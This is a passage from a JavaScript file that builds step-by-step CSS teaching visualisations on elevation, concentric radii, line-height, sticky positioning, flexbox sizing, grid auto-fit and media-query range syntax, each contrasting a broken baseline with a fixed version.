                        { t: "Surface step: #0b0d10 -> #11151a", c: "is-act" },
                        { t: "Specular border: 1px solid rgb(255 255 255 / 0.08)", c: "is-act" },
                    ]),
                    note: "Step 2: Because black drop shadows vanish into dark page floors, step raised card surfaces slightly lighter with a subtle <code>8%</code> white rim.",
                },
                {
                    stage: rowHTML("Dark Depth Cue 3", [{ t: "box-shadow: 0 1px 2px rgb(0 0 0 / 0.3), 0 14px 28px -8px rgb(0 0 0 / 0.55)", c: "is-done" }]),
                    note: "Step 3: Negative spread (<code>-8px</code>) tucks the diffused shadow cleanly under the bottom edge without muddy side halos.",
                },
                {
                    stage: rowHTML("Icon Binding", [{ t: "<svg stroke='currentColor'> -> syncs automatically with text hover & themes", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Pair verified <code>&gt;= 4.5:1</code> contrast with 3-cue dark elevation and <code>currentColor</code> vector icons.",
                },
            ]);
        },
    };

    VIZ["q09-concentric-elevation"] = {
        title: "Concentric Corner Geometry: R_inner = R_outer - Padding",
        legend: [["lg-out", "pinched equal radii"], ["lg-done", "concentric 20px / 8px radii"], ["lg-act", "computing"]],
        options: [
            { value: "concentric", label: "Optimal: calc(var(--outer-radius) - var(--pad))" },
            { value: "pinched", label: "Baseline: 16px Outer + 16px Inner (Pinched!)" },
        ],
        build(opt = "concentric") {
            if (opt === "pinched") {
                return buildTraceFrames([
                    {
                        stage: rowHTML("Declarations", [{ t: ".card { padding: 12px; border-radius: 16px }", c: "is-act" }, { t: ".thumb { border-radius: 16px }", c: "is-out" }]),
                        note: "Step 1: Developer copies <code>border-radius: 16px</code> onto both the outer card and inner thumbnail.",
                    },
                    {
                        stage: rowHTML("Curvature Centers", [{ t: "Outer arc center = (16, 16)", c: "is-cmp" }, { t: "Inner arc center = (12+16, 12+16) = (28, 28)!", c: "is-out" }]),
                        note: "Step 2: The two corner circles do NOT share an origin — their centers are offset diagonally!",
                    },
                    {
                        stage: rowHTML("Gutter Distortion", [{ t: "Straight edge gap = 12.0px | 45-deg corner gap swells to 16.9px!", c: "is-out" }]),
                        note: "Step 3: The frame thickness looks optically swollen and pinched at all four corners.",
                    },
                    {
                        stage: rowHTML("fix", [{ t: "Set inner radius = max(0px, outer-radius - padding)", c: "is-done" }]),
                        note: "<b>Conclusion.</b> Equal outer and inner <code>border-radius</code> values always clash across positive padding.",
                    },
                ]);
            }
            return buildTraceFrames([
                {
                    stage: rowHTML("Step 1: Coupled Tokens", [{ t: "--outer-radius: 20px", c: "is-act" }, { t: "--pad: 12px", c: "is-act" }]),
                    note: "Step 1: Store outer radius (<code>20px</code>) and padding (<code>12px</code>) as local custom properties on the card.",
                },
                {
                    stage: rowHTML("Step 2: Derived Inner Radius", [{ t: "border-radius: calc(var(--outer-radius) - var(--pad)) -> 8px", c: "is-done" }]),
                    note: "Step 2: Inner thumbnail computes <code>20px - 12px = 8px</code> automatically.",
                },
                {
                    stage: rowHTML("Shared Arc Origin", [{ t: "Outer center = (20, 20) | Inner center = (12+8, 12+8) = (20, 20)!", c: "is-done" }]),
                    note: "Step 3: Both arcs sweep around the exact same <code>(20, 20)</code> geometric center point!",
                },
                {
                    stage: rowHTML("Optical Result", [{ t: "Exact 12.0px uniform gutter along straight edges AND 45-deg corners", c: "is-done" }]),
                    note: "<b>Conclusion.</b> <code>R_inner = R_outer - padding</code> produces crisp, calm concentric card framing.",
                },
            ]);
        },
    };

    VIZ["t10-typography-measure"] = {
        title: "Line-Height Inheritance: Fixed 24px Collision vs Unitless 1.5 Multiplier",
        legend: [["lg-out", "glyph collision"], ["lg-done", "scaled line-box + 65ch measure"], ["lg-act", "inheriting"]],
        options: [
            { value: "unitless", label: "Optimal: line-height: 1.5 + max-inline-size: 65ch" },
            { value: "fixed-px", label: "Baseline: body { line-height: 24px } Collision!" },
        ],
        build(opt = "unitless") {
            if (opt === "fixed-px") {
                return buildTraceFrames([
                    {
                        stage: rowHTML("1. Root Rule", [{ t: "body { font-size: 16px; line-height: 24px } (or 150%)", c: "is-act" }]),
                        note: "Step 1: <code>line-height: 24px</code> (or <code>150%</code>) resolves to a fixed computed length of <code>24px</code> on <code>&lt;body&gt;</code>.",
                    },
                    {
                        stage: rowHTML("2. CSS Inheritance", [{ t: "Child <h1> (font-size: 36px) inherits literal 24px line-height!", c: "is-out" }]),
                        note: "Step 2: Descendants inherit the computed <code>24px</code> length — NOT the <code>1.5</code> ratio!",
                    },
                    {
                        stage: layoutStageSVG(760, 126, "36px Heading Glyphs Inside 24px Line Boxes -> -12px Overlap!", [
                            { x: 60, y: 32, w: 620, h: 42, label: "Line 1: Designing Idempotent (36px tall)", state: "n-out" },
                            { x: 60, y: 56, w: 620, h: 42, label: "Line 2: Webhook Consumers (collides 12px into Line 1!)", state: "n-out" },
                        ]),
                        note: "Step 3: Whenever <code>&lt;h1&gt;</code> wraps onto two lines on mobile, descenders and ascenders crash into each other!",
                    },
                    {
                        stage: rowHTML("fix", [{ t: "Always write unitless line-height: 1.5 (never px or % on containers!)", c: "is-done" }]),
                        note: "<b>Conclusion.</b> Length and percentage <code>line-height</code> values break descendant headings; unitless numbers scale cleanly.",
                    },
                ]);
            }
            return buildTraceFrames([
                {
                    stage: rowHTML("1. Unitless Multiplier", [{ t: "body { line-height: 1.6 } -> passes raw 1.6 factor to children!", c: "is-act" }]),
                    note: "Step 1: Declaring unitless <code>1.6</code> tells every descendant to multiply <code>1.6 × its own computed font-size</code>.",
                },
                {
                    stage: rowHTML("2. Heading Tightening", [{ t: "h1, h2 { line-height: 1.15; max-inline-size: 26ch; text-wrap: balance }", c: "is-done" }]),
                    note: "Step 2: Large headings tighten to <code>1.15</code> (`36px × 1.15 = 41.4px`) and equalize line widths via <code>text-wrap: balance</code>.",
                },
                {
                    stage: layoutStageSVG(760, 136, "Comfortable 65ch Prose Measure + Balanced Multi-Line Heading", [
                        { x: 60, y: 28, w: 460, h: 40, label: "h1 (41.4px line box, balanced 2 lines)", state: "n-done" },
                        { x: 60, y: 78, w: 510, h: 40, label: "p (max-inline-size: 65ch, 25.6px line box)", state: "n-done" },
                    ]),
                    note: "Step 3: Body copy caps at <code>65ch</code> (`45–75` characters), keeping eye return sweeps effortless across wide monitors.",
                },
                {
                    stage: rowHTML("Live Numbers Bonus", [{ t: "font-variant-numeric: tabular-nums -> 0px sideways timer jitter", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Unitless <code>line-height</code>, <code>65ch</code> measure, <code>text-wrap: balance</code>, and <code>tabular-nums</code> handle 99% of UI typography.",
                },
            ]);
        },
    };

    VIZ["q10-typography-fix"] = {
        title: "Article Typography Repair: Balance, 65ch Measure & Long-URL Wrapping",
        legend: [["lg-out", "orphan / overflow"], ["lg-done", "balanced & wrapped"], ["lg-act", "applying rule"]],
        options: [
            { value: "clean", label: "Optimal: 1.65 + 65ch + balance + break-word" },
            { value: "broken", label: "Baseline: 22px Line-Height + Unbounded URL" },
        ],
        build(opt = "clean") {
            if (opt === "broken") {
                return buildTraceFrames([
                    {
                        stage: rowHTML("Defect 1: Crushed h1", [{ t: "40px h1 inside inherited 22px line-box -> -18px vertical overlap!", c: "is-out" }]),
                        note: "Fixed <code>22px</code> body line-height crushes <code>2.5rem (40px)</code> headings.",
                    },
                    {
                        stage: rowHTML("Defect 2: Orphan Title Word", [{ t: "Line 1: 'Designing Idempotent Webhook Consumers at' | Line 2: 'Scale'", c: "is-out" }]),
                        note: "Default greedy wrapping leaves a lonely 5-letter orphan word dangling on line 2.",
                    },
                    {
                        stage: rowHTML("Defect 3: 145ch Desktop Line", [{ t: "Paragraph stretches 1380px wide across 1440px monitor", c: "is-out" }]),
                        note: "Unbounded line length causes readers to re-read or skip lines on return eye sweeps.",
                    },
                    {
                        stage: rowHTML("Defect 4: Mobile URL Overflow", [{ t: "96-char hex webhook URL blows 360px screen out to 680px!", c: "is-out" }]),
                        note: "<b>Conclusion.</b> Unconstrained prose breaks readability on wide screens and overflows narrow screens.",
                    },
                ]);
            }
            return buildTraceFrames([
                {
                    stage: rowHTML("1. Unitless Rhythm", [{ t: ".prose-clean { line-height: 1.65; overflow-wrap: break-word }", c: "is-act" }]),
                    note: "Step 1: Set unitless <code>1.65</code> prose leading and enable emergency soft-breaking on long unspaced URLs.",
                },
                {
                    stage: rowHTML("2. Balanced Heading", [{ t: "h1 { line-height: 1.15; max-inline-size: 26ch; text-wrap: balance }", c: "is-done" }]),
                    note: "Step 2: <code>text-wrap: balance</code> splits the title into two harmonious half-width lines at <code>46px</code> leading.",
                },
                {
                    stage: rowHTML("3. 65ch Measure + Pretty", [{ t: "p, li { max-inline-size: 65ch; text-wrap: pretty }", c: "is-done" }]),
                    note: "Step 3: Paragraphs lock at comfortable <code>65ch</code> measure and avoid trailing single-word orphans.",
                },
                {
                    stage: rowHTML("360px Mobile Check", [{ t: "Webhook URL breaks cleanly inside 360px card -> 0px horizontal scroll!", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Four modern CSS properties make long-form articles effortless to read from 320px phones to 4K screens.",
                },
            ]);
        },
    };

    /* ======================================================================
       UNIT 3 — BASIC: EVERYDAY LAYOUT, RESPONSIVENESS & RECAP (Topics 11–15)
       ====================================================================== */

    VIZ["t11-positioning-modes"] = {
        title: "CSS Positioning Modes: static, relative, absolute, fixed & sticky",
        legend: [["lg-idle", "normal flow"], ["lg-act", "positioned element"], ["lg-cmp", "containing anchor / ghost slot"], ["lg-done", "pinned"]],
        build() {
            return buildTraceFrames([
                {
                    stage: layoutStageSVG(760, 140, "1. position: static (Default Normal Flow — inset & z-index inert)", [
                        { x: 40, y: 42, w: 200, h: 52, label: "Box A (static)", state: "n-idle" },
                        { x: 260, y: 42, w: 200, h: 52, label: "Box B (static)", state: "n-idle" },
                        { x: 480, y: 42, w: 200, h: 52, label: "Box C (static)", state: "n-idle" },
                    ]),
                    note: "Mode 1 (<code>static</code>): Elements stack in normal flow; <code>top</code>/<code>left</code> and <code>z-index</code> have no effect.",
                },
                {
                    stage: layoutStageSVG(760, 140, "2. position: relative (Keeps Ghost Slot + Becomes Anchor for Children)", [
                        { x: 40, y: 42, w: 200, h: 52, label: "Box A", state: "n-idle" },
                        { x: 260, y: 42, w: 200, h: 52, label: "Ghost Slot Reserved!", state: "n-cmp" },
                        { x: 276, y: 28, w: 200, h: 52, label: "Box B (top:-14, left:+16)", state: "n-act" },
                        { x: 480, y: 42, w: 200, h: 52, label: "Box C (0px shift!)", state: "n-idle" },
                    ]),
                    note: "Mode 2 (<code>relative</code>): Original flow space remains reserved so siblings never shift, and absolute children anchor here.",
                },
                {
                    stage: layoutStageSVG(760, 140, "3. position: absolute (Out of Flow -> Nearest Non-Static Ancestor)", [
                        { x: 40, y: 34, w: 360, h: 86, label: "article.card (position: relative)", state: "n-cmp" },
                        { x: 306, y: 42, w: 84, h: 28, label: ".badge (8,8)", state: "n-act" },
                        { x: 424, y: 34, w: 280, h: 86, label: "Next Card", state: "n-idle" },
                    ]),
                    note: "Mode 3 (<code>absolute</code>): Leaves normal flow completely and measures <code>inset</code> from its nearest positioned ancestor's padding box.",
                },
                {
                    stage: layoutStageSVG(760, 140, "4. position: sticky; top: 16px (Normal Flow Until Threshold -> Pins Inside Parent)", [
                        { x: 40, y: 34, w: 180, h: 52, label: "aside.toc (pinned @ 16px)", state: "n-done" },
                        { x: 240, y: 34, w: 480, h: 88, label: "main (scrolling past y = 1200px...)", state: "n-act" },
                    ]),
                    note: "Mode 4 (<code>sticky</code>): Scrolls normally until hitting <code>top: 16px</code>, stays pinned within its parent box, and scrolls away with its parent's bottom edge.",
                },
                {
                    stage: rowHTML("Mode 5: position: fixed", [{ t: "Pins to viewport — UNLESS an ancestor sets transform / filter / backdrop-filter!", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Use <code>relative</code> to anchor <code>absolute</code> badges, <code>sticky</code> for section headers/sidebars, and Top Layer when escaping <code>transform</code> parents.",
                },
            ]);
        },
    };

    VIZ["q11-sticky-debug"] = {
        title: "Why position: sticky Fails: Ancestor overflow: hidden + Grid Stretch",
        legend: [["lg-out", "sticky broken"], ["lg-done", "sticks cleanly @ top: 24px"], ["lg-act", "diagnosing"]],
        options: [
            { value: "fixed", label: "Optimal: overflow-x: clip + align-self: start" },
            { value: "broken", label: "Baseline: overflow: hidden + Stretched 3000px Aside" },
        ],
        build(opt = "fixed") {
            if (opt === "broken") {
                return buildTraceFrames([
                    {
                        stage: layoutStageSVG(760, 146, "Grid Default align-self: stretch -> .toc Stretches to Full 3000px!", [
                            { x: 40, y: 34, w: 190, h: 92, label: ".toc (height = 3000px!)", state: "n-out" },
                            { x: 250, y: 34, w: 460, h: 92, label: "main (height = 3000px)", state: "n-cmp" },
                        ]),
                        note: "Culprit 1: Because CSS Grid defaults to <code>align-self: stretch</code>, <code>.toc</code> is already as tall as its parent track — zero room to slide!",
                    },
                    {
                        stage: rowHTML("Culprit 2", [{ t: ".page-shell { overflow: hidden } creates intermediate scroll container!", c: "is-out" }]),
                        note: "Culprit 2: Any ancestor with <code>overflow: hidden | auto | scroll</code> between <code>.toc</code> and <code>window</code> intercepts sticky scroll tracking!",
                    },
                    {
                        stage: rowHTML("Scroll Test (y = 400px)", [{ t: ".toc scrolls off top of screen as if position: static!", c: "is-out" }]),
                        note: "Both culprits silently neutralize <code>position: sticky; top: 24px</code> without throwing any console error.",
                    },
                    {
                        stage: rowHTML("diagnosis", [{ t: "Replace overflow:hidden with overflow:clip AND add align-self:start", c: "is-done" }]),
                        note: "<b>Conclusion.</b> Always verify ancestor <code>overflow</code> and cross-axis <code>align-self</code> whenever <code>sticky</code> refuses to stick.",
                    },
                ]);
            }
            return buildTraceFrames([
                {
                    stage: rowHTML("Fix 1: Lossless Clip", [{ t: ".page-shell { overflow-x: clip } (0 scroll container created!)", c: "is-act" }]),
                    note: "Step 1: <code>overflow-x: clip</code> clips horizontal decorative glows without creating a scroll container, keeping viewport sticky alive!",
                },
                {
                    stage: layoutStageSVG(760, 146, "Fix 2: .toc { align-self: start } -> Shrinks to 320px Inside 3000px Track", [
                        { x: 40, y: 34, w: 190, h: 46, label: ".toc (320px tall, pinned @ 24px!)", state: "n-done" },
                        { x: 250, y: 34, w: 460, h: 92, label: "main (2680px runway for .toc to slide along)", state: "n-act" },
                    ]),
                    note: "Step 2: <code>align-self: start</code> shrinks <code>.toc</code> to its natural content height so it slides cleanly down the <code>3000px</code> row.",
                },
                {
                    stage: rowHTML("Fix 3: Tall TOC Guard", [{ t: "max-block-size: calc(100dvh - 48px); overflow-y: auto", c: "is-done" }]),
                    note: "Step 3: Capping max height lets a 50-item TOC scroll internally while staying pinned at <code>top: 24px</code>.",
                },
                {
                    stage: rowHTML("Verified Scroll", [{ t: "Pins @ 24px through entire article, then exits cleanly with footer", c: "is-done" }]),
                    note: "<b>Conclusion.</b> <code>overflow-x: clip</code> + <code>align-self: start</code> + <code>max-block-size</code> is the bulletproof sticky-sidebar recipe.",
                },
            ]);
        },
    };

    VIZ["t12-flexbox-math"] = {
        title: "Flexbox Space Distribution: Positive flex-grow vs Weighted flex-shrink",
        legend: [["lg-act", "calculating delta"], ["lg-done", "resolved pixel width"], ["lg-cmp", "initial flex-basis"]],
        options: [
            { value: "grow", label: "Positive Space (600px Row, grow 1 : 3)" },
            { value: "shrink", label: "Overflow Shrink (300px Row, Weighted by Basis!)" },
        ],
        build(opt = "grow") {
            if (opt === "shrink") {
                return buildTraceFrames([
                    {
                        stage: layoutStageSVG(760, 132, "300px Row | Item A basis=200px, Item B basis=300px (Total = 500px)", [
                            { x: 40, y: 40, w: 220, h: 50, label: "A (basis: 200px, shrink: 1)", state: "n-cmp" },
                            { x: 268, y: 40, w: 330, h: 50, label: "B (basis: 300px, shrink: 1)", state: "n-cmp" },
                        ]),
                        note: "Step 1: Hypothetical sum is <code>200 + 300 = 500px</code> inside a <code>300px</code> container → <code>-200px</code> negative overflow.",
                    },
                    {
                        stage: rowHTML("Weighted Factors", [
                            { t: "A: shrink(1) * basis(200) = 200", c: "is-act" },
                            { t: "B: shrink(1) * basis(300) = 300 (Sum = 500)", c: "is-act" },
                        ]),
                        note: "Step 2: CSS Flexbox weights shrinkage by <code>flex-shrink × flex-basis</code> (<code>200 : 300</code> = <code>40% : 60%</code>), NOT naive 50/50!",
                    },
                    {
                        stage: rowHTML("Pixel Deductions", [
                            { t: "A loses 40% * 200px = -80px -> 120px", c: "is-act" },
                            { t: "B loses 60% * 200px = -120px -> 180px", c: "is-act" },
                        ]),
                        note: "Step 3: Larger <code>300px</code> Item B absorbs <code>-120px</code> while smaller <code>200px</code> Item A absorbs <code>-80px</code>.",
                    },
                    {
                        stage: layoutStageSVG(760, 132, "Resolved 300px Row: A = 120px + B = 180px (Exact 300px Fit!)", [
                            { x: 40, y: 40, w: 144, h: 50, label: "Item A = 120px", state: "n-done" },
                            { x: 192, y: 40, w: 216, h: 50, label: "Item B = 180px", state: "n-done" },
                        ]),
                        note: "<b>Conclusion.</b> Basis-weighted shrinkage compresses both items by an equal percentage (<code>-40%</code> each) so small items never crush to zero early.",
                    },
                ]);
            }
            return buildTraceFrames([
                {
                    stage: layoutStageSVG(760, 132, "600px Row | Item A (basis: 100px, grow: 1) + Item B (basis: 100px, grow: 3)", [
                        { x: 40, y: 40, w: 110, h: 50, label: "A (100px)", state: "n-cmp" },
                        { x: 158, y: 40, w: 110, h: 50, label: "B (100px)", state: "n-cmp" },
                        { x: 276, y: 40, w: 440, h: 50, label: "+400px Positive Free Space", state: "n-act" },
                    ]),
                    note: "Step 1: Reserve base sizes (<code>100px + 100px = 200px</code>), leaving <code>600 - 200 = +400px</code> positive free space.",
                },
                {
                    stage: rowHTML("Grow Ratio (1 : 3)", [{ t: "Total grow units = 1 + 3 = 4 -> 1 unit = 100px", c: "is-act" }]),
                    note: "Step 2: Sum <code>flex-grow</code> factors (<code>1 + 3 = 4</code>); each grow share is worth <code>400 / 4 = 100px</code>.",
                },
                {
                    stage: rowHTML("Add Shares to Basis", [{ t: "A = 100 + 100 = 200px", c: "is-act" }, { t: "B = 100 + 300 = 400px", c: "is-act" }]),
                    note: "Step 3: Item A adds <code>1 × 100px</code>; Item B adds <code>3 × 100px</code>.",
                },
                {
                    stage: layoutStageSVG(760, 132, "Resolved 600px Row: Item A = 200px | Item B = 400px", [
                        { x: 40, y: 40, w: 220, h: 50, label: "Item A = 200px", state: "n-done" },
                        { x: 268, y: 40, w: 448, h: 50, label: "Item B = 400px", state: "n-done" },
                    ]),
                    note: "<b>Conclusion.</b> Positive space divides purely by <code>flex-grow</code>; use <code>flex: 1</code> (<code>basis: 0%</code>) when items must end at equal total widths.",
                },
            ]);
        },
    };

    VIZ["q12-flex-min-width-zero"] = {
        title: "The #1 Flexbox Bug: Ellipsis Blowout vs min-inline-size: 0",
        legend: [["lg-out", "512px blowout + crushed icon"], ["lg-done", "320px locked + crisp ellipsis"], ["lg-act", "fixing"]],
        options: [
            { value: "fixed", label: "Optimal: min-inline-size: 0 + flex-shrink: 0" },
            { value: "blowout", label: "Baseline: Default min-width: auto Blowout!" },
        ],
        build(opt = "fixed") {
            if (opt === "blowout") {
                return buildTraceFrames([
                    {
                        stage: rowHTML("Setup", [{ t: "320px .file-row -> [20px SVG] + [.file-meta > span.nowrap] + [Download]", c: "is-act" }]),
                        note: "Initial scene: <code>.file-name</code> inside <code>.file-meta</code> has <code>white-space: nowrap; overflow: hidden; text-overflow: ellipsis;</code>.",
                    },
                    {
                        stage: rowHTML("Spec Trap", [{ t: ".file-meta defaults to min-width: auto === min-content (460px filename!)", c: "is-out" }]),
                        note: "Step 1: Flexbox sets default <code>min-width: auto</code>, forbidding <code>.file-meta</code> from shrinking narrower than its <code>460px</code> unbreakable child!",
                    },
                    {
                        stage: layoutStageSVG(760, 132, "320px Card Blown Out to 512px + SVG Crushed to 4px!", [
                            { x: 30, y: 40, w: 24, h: 48, label: "4px", state: "n-out" },
                            { x: 60, y: 40, w: 540, h: 48, label: "production-heap-snapshot-2026-12-11-eu-west.heapsnapshot", state: "n-out" },
                            { x: 606, y: 40, w: 120, h: 48, label: "Download", state: "n-out" },
                        ]),
                        note: "Step 2: Because <code>.file-meta</code> stays <code>460px</code> wide, <code>.file-name</code> never overflows its immediate parent, so <code>ellipsis</code> never triggers!",
                    },
                    {
                        stage: rowHTML("diagnosis", [{ t: "Unprotected SVG (flex-shrink:1) squashes while min-width:auto blocks truncation", c: "is-out" }]),
                        note: "<b>Conclusion.</b> Always set <code>min-inline-size: 0</code> on text flex items and <code>flex-shrink: 0</code> on icons.",
                    },
                ]);
            }
            return buildTraceFrames([
                {
                    stage: rowHTML("Step 1: Guard Icon & CTA", [{ t: ".file-icon, .file-btn { flex-shrink: 0 }", c: "is-act" }]),
                    note: "Step 1: Protect fixed-width iconography (<code>20px</code>) and the <code>Download</code> button from compression.",
                },
                {
                    stage: rowHTML("Step 2: Unlock Flex Floor", [{ t: ".file-meta { flex: 1; min-inline-size: 0 }", c: "is-act" }]),
                    note: "Step 2: <code>min-inline-size: 0</code> lowers <code>.file-meta</code>'s shrink floor from <code>460px</code> down to <code>0px</code>!",
                },
                {
                    stage: rowHTML("Step 3: Ellipsis Engages", [{ t: ".file-meta shrinks to 196px -> child .file-name truncates cleanly at 196px!", c: "is-done" }]),
                    note: "Step 3: Now that <code>.file-meta</code> is constrained to <code>196px</code>, <code>overflow: hidden; text-overflow: ellipsis</code> activates.",
                },
                {
                    stage: layoutStageSVG(760, 132, "Locked 320px Card: Crisp 20px Icon + Truncated Filename + Button Inside!", [
                        { x: 40, y: 40, w: 56, h: 48, label: "20px", state: "n-done" },
                        { x: 104, y: 40, w: 260, h: 48, label: "production-heap-snap...", state: "n-done" },
                        { x: 372, y: 40, w: 112, h: 48, label: "Download", state: "n-done" },
                    ]),
                    note: "<b>Conclusion.</b> <code>min-inline-size: 0</code> on text flex items is mandatory whenever inner children truncate or scroll horizontally.",
                },
            ]);
        },
    };

    VIZ["t13-grid-autofit"] = {
        title: "CSS Grid repeat(auto-fill vs auto-fit, minmax(220px, 1fr)) With 2 Items",
        legend: [["lg-done", "active card track"], ["lg-cmp", "empty preserved slot"], ["lg-act", "solving tracks"]],
        options: [
            { value: "auto-fit", label: "auto-fit (Collapses Empty Tracks -> 472px Cards)" },
            { value: "auto-fill", label: "auto-fill (Keeps 4 Tracks -> 228px Cards + 2 Empty)" },
        ],
        build(opt = "auto-fit") {
            if (opt === "auto-fill") {
                return buildTraceFrames([
                    {
                        stage: rowHTML("1. Measure Container", [{ t: "Container = 960px | gap = 16px | min = 220px", c: "is-act" }]),
                        note: "Step 1: Grid solver measures available inline space (<code>960px</code>) against minimum column + gap (<code>220 + 16 = 236px</code>).",
                    },
                    {
                        stage: rowHTML("2. Max Column Count", [{ t: "floor((960 + 16) / 236) = 4 explicit column tracks generated", c: "is-act" }]),
                        note: "Step 2: Four tracks fit without violating the <code>220px</code> minimum (`4 × 220 + 3 × 16 = 928px <= 960px`).",
                    },
                    {
                        stage: layoutStageSVG(760, 132, "3. auto-fill Preserves Empty Tracks 3 & 4 at Full 1fr Share (228px Each)", [
                            { x: 28, y: 40, w: 166, h: 54, label: "Card 1 (228px)", state: "n-done" },
                            { x: 206, y: 40, w: 166, h: 54, label: "Card 2 (228px)", state: "n-done" },
                            { x: 384, y: 40, w: 166, h: 54, label: "(empty 228px)", state: "n-cmp" },
                            { x: 562, y: 40, w: 166, h: 54, label: "(empty 228px)", state: "n-cmp" },
                        ]),
                        note: "Step 3: Even with only 2 cards in the DOM, <code>auto-fill</code> keeps tracks 3 & 4 open at <code>228px</code>.",
                    },
                    {
                        stage: rowHTML("Use Case", [{ t: "Ideal for photo/file grids where 2 items should stay compact left-aligned tiles", c: "is-done" }]),
                        note: "<b>Conclusion.</b> <code>auto-fill</code> maintains uniform multi-column tile sizing even when a filtered result set has only 1–2 items.",
                    },
                ]);
            }
            return buildTraceFrames([
                {
                    stage: rowHTML("1. Measure Container", [{ t: "Container = 960px | gap = 16px | min = 220px -> 4 candidate tracks", c: "is-act" }]),
                    note: "Step 1: Like <code>auto-fill</code>, <code>auto-fit</code> starts by computing <code>4</code> candidate tracks across <code>960px</code>.",
                },
                {
                    stage: rowHTML("2. Place DOM Items", [{ t: "Card 1 -> Col 1 | Card 2 -> Col 2 | Cols 3 & 4 are EMPTY", c: "is-act" }]),
                    note: "Step 2: Only 2 cards exist, leaving candidate tracks 3 and 4 completely empty.",
                },
                {
                    stage: rowHTML("3. Collapse Empty Tracks", [{ t: "auto-fit collapses empty Cols 3 & 4 to 0px width (and drops their gaps)!", c: "is-act" }]),
                    note: "Step 3: Empty tracks fold to <code>0px</code>, freeing all <code>960 - 16 = 944px</code> for the two occupied <code>1fr</code> tracks!",
                },
                {
                    stage: layoutStageSVG(760, 132, "4. Both Cards Stretch Cleanly to 472px Each (472 + 16 + 472 = 960px)", [
                        { x: 28, y: 40, w: 344, h: 54, label: "Card 1 (472px)", state: "n-done" },
                        { x: 388, y: 40, w: 344, h: 54, label: "Card 2 (472px)", state: "n-done" },
                    ]),
                    note: "<b>Conclusion.</b> <code>auto-fit</code> collapses empty tracks to <code>0px</code> so remaining cards expand evenly across the full container.",
                },
            ]);
        },
    };

    VIZ["q13-intrinsic-grid"] = {
        title: "Narrow Viewport Safety: minmax(240px, 1fr) vs minmax(min(100%, 240px), 1fr)",
        legend: [["lg-out", "20px horizontal overflow"], ["lg-done", "0px overflow at every width"], ["lg-act", "evaluating min()"]],
        options: [
            { value: "safe", label: "Optimal: minmax(min(100%, 240px), 1fr)" },
            { value: "overflow", label: "Baseline: minmax(240px, 1fr) at 220px Container" },
        ],
        build(opt = "safe") {
            if (opt === "overflow") {
                return buildTraceFrames([
                    {
                        stage: rowHTML("Desktop (960px)", [{ t: "minmax(240px, 1fr) -> 3 columns of 309px (looks fine!)", c: "is-done" }]),
                        note: "Step 1: On wide screens, bare <code>minmax(240px, 1fr)</code> appears to work normally.",
                    },
                    {
                        stage: rowHTML("200% Zoom / Split View", [{ t: "320px screen at 150% zoom + 20px padding -> inner container = 220px!", c: "is-act" }]),
                        note: "Step 2: User zooms text or opens a narrow mobile/split window where inner container width is <code>220px</code>.",
                    },
                    {
                        stage: layoutStageSVG(760, 132, "220px Container Forced to Hold 240px Track -> +20px Horizontal Scrollbar!", [
                            { x: 60, y: 40, w: 360, h: 52, label: "220px Container", state: "n-cmp" },
                            { x: 60, y: 40, w: 420, h: 52, label: "240px Rigid Track (+20px OVERFLOW!)", state: "n-out" },
                        ]),
                        note: "Step 3: Because <code>minmax(min, max)</code> gives <code>min</code> priority when <code>min &gt; max</code>, the column locks at <code>240px</code> and overflows!",
                    },
                    {
                        stage: rowHTML("WCAG 1.4.10 Failure", [{ t: "2-dimensional scrolling triggered on narrow zoomed viewports", c: "is-out" }]),
                        note: "<b>Conclusion.</b> Never pass an uncapped pixel literal as the minimum of <code>minmax(240px, 1fr)</code>.",
                    },
                ]);
            }
            return buildTraceFrames([
                {
                    stage: rowHTML("Formula", [{ t: "grid-template-columns: repeat(auto-fit, minmax(min(100%, 240px), 1fr))", c: "is-act" }]),
                    note: "Step 1: Replace bare <code>240px</code> with <code>min(100%, 240px)</code> as the track minimum.",
                },
                {
                    stage: rowHTML("At 960px Container", [{ t: "min(960px, 240px) = 240px -> 3 crisp multi-column tracks!", c: "is-done" }]),
                    note: "Step 2: Whenever container width exceeds <code>240px</code>, <code>240px</code> is smaller and acts as the column wrap threshold.",
                },
                {
                    stage: layoutStageSVG(760, 132, "At 220px Container: min(220px, 240px) = 220px -> 0.00px Overflow!", [
                        { x: 60, y: 40, w: 360, h: 52, label: "1 Column Track = 220px (100% fit!)", state: "n-done" },
                    ]),
                    note: "Step 3: Whenever container width drops below <code>240px</code>, <code>100%</code> becomes smaller and lowers the floor seamlessly!",
                },
                {
                    stage: rowHTML("Zero Media Queries", [{ t: "Overflow-proof from 160px watches through 3840px 4K displays", c: "is-done" }]),
                    note: "<b>Conclusion.</b> <code>repeat(auto-fit, minmax(min(100%, 240px), 1fr))</code> is the gold-standard intrinsic CSS Grid idiom.",
                },
            ]);
        },
    };

    VIZ["t14-media-queries"] = {
        title: "Media Queries Level 4 Range Syntax & rem Breakpoint Zoom Adaptation",
        legend: [["lg-out", "767.6px dead zone!"], ["lg-done", "watertight match"], ["lg-act", "evaluating"]],
        options: [
            { value: "range-rem", label: "Modern: Mobile-First + @media (width >= 48rem)" },
            { value: "dead-zone", label: "Legacy: max-width: 767px / min-width: 768px @ 767.6px" },
        ],
        build(opt = "range-rem") {
            if (opt === "dead-zone") {
                return buildTraceFrames([
                    {
                        stage: rowHTML("Split Query Anti-Pattern", [{ t: "@media (max-width: 767px)", c: "is-cmp" }, { t: "@media (min-width: 768px)", c: "is-cmp" }]),
                        note: "Step 1: Stylesheet partitions mobile and desktop rules across <code>767px</code> and <code>768px</code>.",
                    },
                    {
                        stage: rowHTML("125% OS Display Scale", [{ t: "960 physical px / 1.25 DPR = 767.6 CSS px!", c: "is-act" }]),
                        note: "Step 2: On a 125%-scaled Windows laptop window, CSS viewport width evaluates to fractional <code>767.6px</code>.",
                    },
                    {
                        stage: panesHTML([
                            { title: "max-width: 767px", items: [{ text: "767.6 <= 767 -> FALSE!", cls: "is-out" }] },
                            { title: "min-width: 768px", items: [{ text: "767.6 >= 768 -> FALSE!", cls: "is-out" }] },
                        ]),
                        note: "Step 3: Neither media query matches — the layout collapses into unstyled raw HTML blocks!",
                    },
                    {
                        stage: rowHTML("fix", [{ t: "Use mobile-first base CSS + @media (width >= 48rem) (or width < 48rem)", c: "is-done" }]),
                        note: "<b>Conclusion.</b> Level 4 range operators (<code>&lt;</code> and <code>&gt;=</code>) leave zero fractional sub-pixel gaps.",
                    },
